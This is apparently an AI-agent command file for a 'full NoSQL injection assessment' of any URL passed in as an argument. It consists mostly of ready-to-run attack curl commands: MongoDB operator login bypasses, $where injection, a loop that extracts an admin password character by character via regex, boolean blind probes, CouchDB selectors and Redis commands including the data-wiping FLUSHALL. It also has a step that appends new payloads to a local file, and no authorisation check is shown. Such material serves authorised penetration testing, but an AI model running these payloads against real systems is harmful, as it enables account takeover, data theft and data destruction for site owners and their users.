# NoSQLi — NoSQL Injection

Target: $ARGUMENTS

Execute a full NoSQL injection assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "nosqli"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find injection points:
- Login forms (username, password, email)
- Search endpoints
- Filter/query parameters
- API endpoints accepting JSON body
- Parameters: id, user, name, email, search, filter, query, q

---

## Phase 3 — Attack

### MongoDB Operator Injection (URL-encoded form params)

**Auth Bypass:**
```bash
curl -s -X POST https://target.com/login \
  -d "username=admin&password[$ne]=invalid"

curl -s -X POST https://target.com/login \
  -d "username=admin&password[$gt]="

curl -s -X POST https://target.com/login \
  -d "username[$ne]=invalid&password[$ne]=invalid"

curl -s -X POST https://target.com/login \
  -d "username[$regex]=.*&password[$regex]=.*"

curl -s -X POST https://target.com/login \
  -d "username[$gt]=&password[$gt]="
```

**JSON Body Injection:**
```bash
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": null}}'

curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": {"$regex": ".*"}, "password": {"$ne": "x"}}'

curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$gt": ""}}'

curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"$where": "this.username == '\''admin'\'' && this.password != '\''x'\''"}' 

curl -s -X POST https://target.com/api/users \
  -H "Content-Type: application/json" \
  -d '{"filter": {"$where": "1==1"}}'
```

**Data Extraction via Regex:**
```bash
# Extract admin password character by character:
for char in a b c d e f g h i j k l m n o p q r s t u v w x y z 0 1 2 3 4 5 6 7 8 9; do
  resp=$(curl -s -X POST https://target.com/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"admin\",\"password\":{\"\$regex\":\"^$char\"}}")
  echo "$char: $resp"
done
```

**Boolean Blind Injection:**
```bash
# True condition:
curl -s -X POST https://target.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"id": {"$gt": 0}}'

# False condition:
curl -s -X POST https://target.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"id": {"$gt": 99999999}}'
```

### Redis Injection
If Redis commands are embedded in user input:
```
KEYS *
CONFIG GET *
INFO
FLUSHALL
```

### CouchDB Injection
```bash
curl -s "https://target.com/api/search?selector={\"$gt\":null}"
```

---

## Phase 4 — Confirm

Confirmed if:
- Auth bypass succeeds (login without valid credentials)
- Data extraction via regex returns user data
- Boolean conditions cause different response behavior

---

## Phase 5 — Report

No confirmed findings: print "No confirmed NoSQLi on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# NoSQL Injection — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Database type, injection point, what was achieved}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact command that confirmed injection}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{login success / data returned confirming exploitation}
```

## Impact
{Concrete — auth bypass / full data access / account takeover}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Validate and sanitize all input before using in database queries. Use ODM/ORM parameterization. Never pass raw user objects directly to MongoDB queries.
```

---

## Phase 6 — Self-Update

Append new confirmed NoSQLi payloads to C:\Users\Harikrishna_Valugond\.claude\commands\nosqli.md.
